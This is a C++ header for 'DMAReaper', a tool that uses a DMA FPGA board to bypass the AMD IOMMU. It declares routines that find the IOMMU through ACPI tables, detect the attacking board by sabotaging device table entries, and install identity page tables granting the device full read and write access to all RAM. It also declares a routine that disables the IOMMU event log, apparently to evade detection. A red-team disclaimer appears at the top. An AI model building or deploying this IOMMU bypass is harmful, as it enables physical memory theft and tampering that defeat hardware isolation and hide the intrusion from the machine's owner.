/**
 * @file DMAReaper.h
 * @brief DMAReaper - AMD IOMMU Bypass via Identity Page Tables
 *
 * This module provides:
 * 1. IOMMU discovery via IVRS ACPI table scanning
 * 2. Auto-detection of DMA device PCI bus number
 * 3. Identity-mapped page table construction for full memory access
 *
 * For authorized security research and red team engagements only.
 */

#pragma once

#include <Windows.h>
#include <cstdint>
#include <string>
#include <vector>
#include <set>

#include "leechcore.h"

//=============================================================================
// Constants
//=============================================================================

constexpr uint32_t PAGE_SIZE = 0x1000;
constexpr uint64_t RAM_SIZE = 0xFFFFFFFF;
constexpr uint64_t DEFAULT_START_ADDR = 0x0;
constexpr uint32_t BATCH_SIZE = 100;

// ACPI 2.0 Table GUID (for EFI Configuration Table lookup)
constexpr uint8_t ACPI20_GUID[] = {
    0x71, 0xE8, 0x68, 0x88,
    0xF1, 0xE4,
    0xD3, 0x11,
    0xBC, 0x22, 0x00, 0x80, 0xC7, 0x3C, 0x88, 0x81
};

//=============================================================================
// ACPI Structures
//=============================================================================

#pragma pack(push, 1)

struct ACPI_TABLE_HEADER {
    char     Signature[4];
    uint32_t Length;
    uint8_t  Revision;
    uint8_t  Checksum;
    char     OEMID[6];
    char     OEMTableID[8];
    uint32_t OEMRevision;
    char     CreatorID[4];
    uint32_t CreatorRevision;
};

struct IVRS_HEADER {
    ACPI_TABLE_HEADER Header;
    uint32_t IVinfo;
    uint64_t Reserved;
};

struct ACPI_RSDP {
    char     Signature[8];      // "RSD PTR "
    uint8_t  Checksum;
    char     OEMID[6];
    uint8_t  Revision;
    uint32_t RsdtAddress;
    uint32_t Length;
    uint64_t XsdtAddress;
    uint8_t  ExtendedChecksum;
    uint8_t  Reserved[3];
};

struct EFI_CONFIGURATION_TABLE {
    uint8_t  VendorGuid[16];
    uint64_t VendorTable;
};

#pragma pack(pop)

//=============================================================================
// AMD IOMMU MMIO Register Offsets
//=============================================================================

namespace AMD_IOMMU_MMIO {
    constexpr uint32_t DEV_TABLE_BASE_LOW  = 0x00;
    constexpr uint32_t DEV_TABLE_BASE_HIGH = 0x04;
    constexpr uint32_t CMD_BUF_BASE_LOW    = 0x08;
    constexpr uint32_t CMD_BUF_BASE_HIGH   = 0x0C;
    constexpr uint32_t EVENT_LOG_BASE_LOW  = 0x10;
    constexpr uint32_t EVENT_LOG_BASE_HIGH = 0x14;
    constexpr uint32_t CONTROL             = 0x18;

    // Control Register bit definitions (AMD IOMMU Spec 48882 Rev 3.10)
    namespace CTRL {
        constexpr uint32_t IommuEn      = (1 << 0);   // IOMMU Enable
        constexpr uint32_t HtTunEn      = (1 << 1);   // HyperTransport Tunnel Enable
        constexpr uint32_t EventLogEn   = (1 << 2);   // Event Log Enable
        constexpr uint32_t EventIntEn   = (1 << 3);   // Event Log Interrupt Enable
        constexpr uint32_t ComWaitIntEn = (1 << 4);   // Completion Wait Interrupt Enable
        constexpr uint32_t InvTimeoutMask = (0x7 << 5); // Invalidation Timeout (bits 7:5)
        constexpr uint32_t PassPW       = (1 << 8);   // Pass Posted Write
        constexpr uint32_t ResPassPW    = (1 << 9);   // Response Pass Posted Write
        constexpr uint32_t Coherent     = (1 << 10);  // Coherent Memory Access
        constexpr uint32_t Isoc         = (1 << 11);  // Isochronous
        constexpr uint32_t CmdBufEn     = (1 << 12);  // Command Buffer Enable
        constexpr uint32_t PPRLogEn     = (1 << 13);  // PPR Log Enable
        constexpr uint32_t PPRIntEn     = (1 << 14);  // PPR Interrupt Enable
    }

    // Status Register bit definitions (AMD IOMMU Spec 48882 Rev 3.10)
    namespace STAT {
        constexpr uint32_t EventOverflow  = (1 << 0);   // Event Log Overflow
        constexpr uint32_t EventLogInt    = (1 << 1);   // Event Log Interrupt
        constexpr uint32_t ComWaitInt     = (1 << 2);   // Completion Wait Interrupt
        constexpr uint32_t EventLogRun    = (1 << 3);   // Event Log Running
        constexpr uint32_t CmdBufRun      = (1 << 4);   // Command Buffer Running
        constexpr uint32_t PPROverflow    = (1 << 5);   // PPR Log Overflow
        constexpr uint32_t PPRInt         = (1 << 6);   // PPR Log Interrupt
        constexpr uint32_t PPRLogRun      = (1 << 7);   // PPR Log Running
        constexpr uint32_t GALogRun       = (1 << 8);   // Guest Virtual APIC Log Running
        constexpr uint32_t GALogOverflow  = (1 << 9);   // Guest Virtual APIC Log Overflow
        constexpr uint32_t GALogInt       = (1 << 10);  // Guest Virtual APIC Log Interrupt
    }

    constexpr uint32_t EXCL_BASE_LOW       = 0x20;
    constexpr uint32_t EXCL_BASE_HIGH      = 0x24;
    constexpr uint32_t EXCL_RANGE_LIMIT    = 0x28;
    constexpr uint32_t EXT_FEATURE         = 0x30;
    constexpr uint32_t PPR_LOG_BASE_LOW    = 0x38;
    constexpr uint32_t PPR_LOG_BASE_HIGH   = 0x3C;
    // Hardware Event registers (per AMD IOMMU Spec 48882)
    // Contains info about hardware events that may prevent normal event logging
    constexpr uint32_t HW_EVENT_UPPER      = 0x40;   // Hardware Event Upper (qword0 of event)
    constexpr uint32_t HW_EVENT_LOWER      = 0x48;   // Hardware Event Lower (qword1 of event)
    constexpr uint32_t HW_EVENT_STATUS     = 0x50;   // Hardware Event Status
    constexpr uint32_t CMD_BUF_HEAD        = 0x2000;  // Command buffer head pointer
    constexpr uint32_t CMD_BUF_TAIL        = 0x2008;  // Command buffer tail pointer
    constexpr uint32_t EVENT_LOG_HEAD      = 0x2010;  // Event log head pointer
    constexpr uint32_t EVENT_LOG_TAIL      = 0x2018;  // Event log tail pointer
    constexpr uint32_t STATUS              = 0x2020;  // IOMMU Status Register
}

// AMD IOMMU Command Types
namespace AMD_IOMMU_CMD {
    constexpr uint8_t COMPLETION_WAIT        = 0x01;
    constexpr uint8_t INVALIDATE_DEVTAB_ENTRY = 0x02;
    constexpr uint8_t INVALIDATE_IOMMU_PAGES = 0x03;
    constexpr uint8_t INVALIDATE_IOTLB_PAGES = 0x04;
    constexpr uint8_t INVALIDATE_INT_TABLE   = 0x05;
}

//=============================================================================
// AMD IOMMU Device Table Entry (DTE) - 32 bytes
//=============================================================================

struct AMD_DEVICE_TABLE_ENTRY {
    uint64_t qword0;  // V, TV, Mode, Page Table Root, IR, IW
    uint64_t qword1;  // Domain ID, etc.
    uint64_t qword2;  // Interrupt Remapping
    uint64_t qword3;  // Reserved
};

//=============================================================================
// AMD IOMMU Event Log Entry - 16 bytes (per AMD IOMMU Specification)
//=============================================================================
// Event types (bits [63:60] of qword1):
//   0x1 = ILLEGAL_DEV_TABLE_ENTRY
//   0x2 = IO_PAGE_FAULT
//   0x3 = DEV_TAB_HARDWARE_ERROR
//   0x4 = PAGE_TAB_HARDWARE_ERROR
//   0x5 = ILLEGAL_COMMAND_ERROR
//   0x6 = COMMAND_HARDWARE_ERROR
//   0x7 = IOTLB_INV_TIMEOUT
//   0x8 = INVALID_DEVICE_REQUEST
//   0x9 = INVALID_PPR_REQUEST
//   0xA = EVENT_COUNTER_ZERO
//=============================================================================
struct AMD_EVENT_LOG_ENTRY {
    uint64_t qword0;  // DeviceID, Domain, Flags (depends on event type)
    uint64_t qword1;  // Event Type [63:60], Address/Data (depends on event type)
};

// Event type codes
namespace AMD_IOMMU_EVENT {
    constexpr uint8_t ILLEGAL_DEV_TABLE_ENTRY   = 0x01;
    constexpr uint8_t IO_PAGE_FAULT             = 0x02;
    constexpr uint8_t DEV_TAB_HARDWARE_ERROR    = 0x03;
    constexpr uint8_t PAGE_TAB_HARDWARE_ERROR   = 0x04;
    constexpr uint8_t ILLEGAL_COMMAND_ERROR     = 0x05;
    constexpr uint8_t COMMAND_HARDWARE_ERROR    = 0x06;
    constexpr uint8_t IOTLB_INV_TIMEOUT         = 0x07;
    constexpr uint8_t INVALID_DEVICE_REQUEST    = 0x08;
    constexpr uint8_t INVALID_PPR_REQUEST       = 0x09;
    constexpr uint8_t EVENT_COUNTER_ZERO        = 0x0A;
}

//=============================================================================
// Logging
//=============================================================================

enum class LogLevel {
    UI,      // Messages shown to user
    Verbose  // Detailed messages for log file
};

typedef void (*LogCallbackFn)(LogLevel level, const char* message, void* userData);

//=============================================================================
// DMAReaper Class
//=============================================================================

class DMAReaper {
public:
    //-------------------------------------------------------------------------
    // Configuration
    //-------------------------------------------------------------------------
    enum class CpuType { Auto = 0, Intel = 1, AMD = 2 };

    struct Config {
        bool verbose = false;
        int intensity = 3;
        uint64_t minAddr = DEFAULT_START_ADDR;
        uint64_t maxAddr = RAM_SIZE;
        CpuType cpuType = CpuType::AMD;
        uint64_t ramSizeGB = 64;
    };

    //-------------------------------------------------------------------------
    // Auto-detection result
    //-------------------------------------------------------------------------
    struct AutoDetectResult {
        bool found = false;
        uint16_t deviceId = 0;
        uint8_t bus = 0;
        uint8_t device = 0;
        uint8_t function = 0;
    };

    //-------------------------------------------------------------------------
    // Diagnostic result (for RunDiagnostics)
    //-------------------------------------------------------------------------
    struct DiagnosticResult {
        // IOMMU MMIO validation
        bool mmioValid = false;
        uint64_t deviceTableBase = 0;
        uint64_t deviceTableSize = 0;
        uint64_t eventLogBase = 0;
        uint64_t eventLogSize = 0;
        uint32_t controlReg = 0;
        uint32_t statusReg = 0;

        // DTE integrity check
        bool dteValid = false;
        bool dteHasIdentityMapping = false;
        bool dteExternalModification = false;  // True if DTE differs from expected
        uint64_t dteQword0 = 0;
        uint64_t dteQword1 = 0;
        uint64_t pageTableRoot = 0;
        int dteMode = 0;
        bool dteIR = false;  // Read permission
        bool dteIW = false;  // Write permission

        // Page table verification
        bool pageTablesValid = false;
        int mappedGB = 0;

        // Event log analysis (from system memory at Event Log Base)
        bool eventLogEnabled = false;
        uint32_t eventCount = 0;
        uint32_t pageFaultCount = 0;
        uint32_t illegalDteCount = 0;
        uint32_t hardwareErrorCount = 0;
        std::vector<AMD_EVENT_LOG_ENTRY> recentEvents;

        // Hardware Event registers (MMIO 0x40, 0x48, 0x50)
        // These capture hardware faults that may not be logged to event log
        bool hwEventValid = false;      // True if HW_EVENT_STATUS indicates valid event
        uint64_t hwEventUpper = 0;      // Hardware Event Upper (qword0)
        uint64_t hwEventLower = 0;      // Hardware Event Lower (qword1)
        uint64_t hwEventStatus = 0;     // Hardware Event Status register

        // Overall status
        bool allPassed = false;
    };

public:
    DMAReaper();
    ~DMAReaper();

    //-------------------------------------------------------------------------
    // Initialization
    //-------------------------------------------------------------------------
    bool Initialize(const char* device = "fpga", const char* remote = nullptr);
    void Close();

    //-------------------------------------------------------------------------
    // Configuration
    //-------------------------------------------------------------------------
    void SetConfig(const Config& config) { m_config = config; }

    void SetLogCallback(LogCallbackFn callback, void* userData) {
        m_logCallback = callback;
        m_logUserData = userData;
    }

    //-------------------------------------------------------------------------
    // Core Operations
    //-------------------------------------------------------------------------

    // Find IOMMU MMIO base address by scanning for IVRS ACPI table
    uint64_t FindIommuMmioBase();

    // Get Device Table base address from IOMMU MMIO registers
    uint64_t GetDeviceTableBase(uint64_t mmioBase);

    // Check if FPGA reports its own bus:dev:fn via USB (no DMA needed)
    // Returns true if available, fills outDeviceId with (bus<<8)|(dev<<3)|func
    bool TryGetFpgaDeviceId(uint16_t* outDeviceId);

    // Auto-detect DMA device by self-sabotage test
    // Temporarily invalidates each device's DTE to find which one is our DMA board
    bool AutoDetectDmaDevice(uint64_t mmioBase, AutoDetectResult* result);

    // Apply identity-mapped page tables to device
    // This gives the device full read+write access to all RAM
    bool PreemptiveProtect(uint64_t mmioBase, uint16_t deviceId);

    //-------------------------------------------------------------------------
    // Diagnostics - Comprehensive IOMMU health check
    //-------------------------------------------------------------------------
    // Runs all diagnostic checks and logs results to UI step by step
    // Returns DiagnosticResult with detailed status of all checks
    DiagnosticResult RunDiagnostics(uint64_t mmioBase, uint16_t deviceId);

    //-------------------------------------------------------------------------
    // Event Log Control
    //-------------------------------------------------------------------------
    // Disable event logging to memory and event interrupts
    // Per AMD IOMMU Spec 48882: clears EventLogEn and EventIntEn bits
    // Events will be discarded, but hardware event registers still capture info
    bool DisableEventLog(uint64_t mmioBase);

    //-------------------------------------------------------------------------
    // Memory Access (public for diagnostics)
    //-------------------------------------------------------------------------
    bool ReadBytes(uint64_t addr, size_t size, uint8_t* buffer);

private:
    //-------------------------------------------------------------------------
    // Memory Access (private)
    //-------------------------------------------------------------------------
    bool WriteBytes(uint64_t addr, size_t size, const uint8_t* buffer);
    uint64_t ReadU64(uint64_t addr);
    uint32_t ReadU32(uint64_t addr);
    bool WriteU64(uint64_t addr, uint64_t value);
    bool WriteU32(uint64_t addr, uint32_t value);

    //-------------------------------------------------------------------------
    // Logging
    //-------------------------------------------------------------------------
    void Log(LogLevel level, const char* fmt, ...);
    void LogUI(const char* fmt, ...);
    void LogVerbose(const char* fmt, ...);

    //-------------------------------------------------------------------------
    // ACPI Table Search
    //-------------------------------------------------------------------------
    uint64_t ScanForIvrsTable(int maxAttempts = 3);
    uint64_t FindIvrsFromRsdp(uint64_t rsdpAddr);
    uint64_t FindAcpiVendorTable(uint64_t efiSystemTableAddr);

    //-------------------------------------------------------------------------
    // Device Table Entry Operations
    //-------------------------------------------------------------------------
    bool ReadDeviceTableEntry(uint64_t deviceTableBase, uint16_t deviceId, AMD_DEVICE_TABLE_ENTRY& dte);
    bool WriteDeviceTableEntry(uint64_t deviceTableBase, uint16_t deviceId, const AMD_DEVICE_TABLE_ENTRY& dte);
    uint64_t GetDeviceTableSize(uint64_t mmioBase);
    bool InvalidateDeviceTableEntry(uint64_t mmioBase, uint16_t deviceId, bool poll = true);
    bool InvalidateIotlbPages(uint64_t mmioBase, uint16_t domainId, bool poll = true);

    //-------------------------------------------------------------------------
    // Page Table Construction
    //-------------------------------------------------------------------------
    uint64_t FindPageTableLocation(uint64_t deviceTableBase, uint64_t mmioBase);
    uint64_t BuildIdentityPageTables(uint64_t baseAddr);

    //-------------------------------------------------------------------------
    // Verification
    //-------------------------------------------------------------------------
    bool IsAlreadyConfigured(uint64_t deviceTableBase, uint16_t deviceId, uint64_t mmioBase);
    bool VerifyPageTables(uint64_t pageTableRoot, int numGbToMap);
    bool VerifyDte(uint64_t deviceTableBase, uint16_t deviceId, uint64_t expectedRoot);

    //-------------------------------------------------------------------------
    // Event Log Operations
    //-------------------------------------------------------------------------
    bool ReadEventLogEntries(uint64_t mmioBase, std::vector<AMD_EVENT_LOG_ENTRY>& entries, uint32_t maxEntries = 64);
    const char* GetEventTypeName(uint8_t eventType);

private:
    HANDLE m_hLC = nullptr;
    Config m_config;
    std::set<uint64_t> m_seenCandidates;
    LogCallbackFn m_logCallback = nullptr;
    void* m_logUserData = nullptr;
};
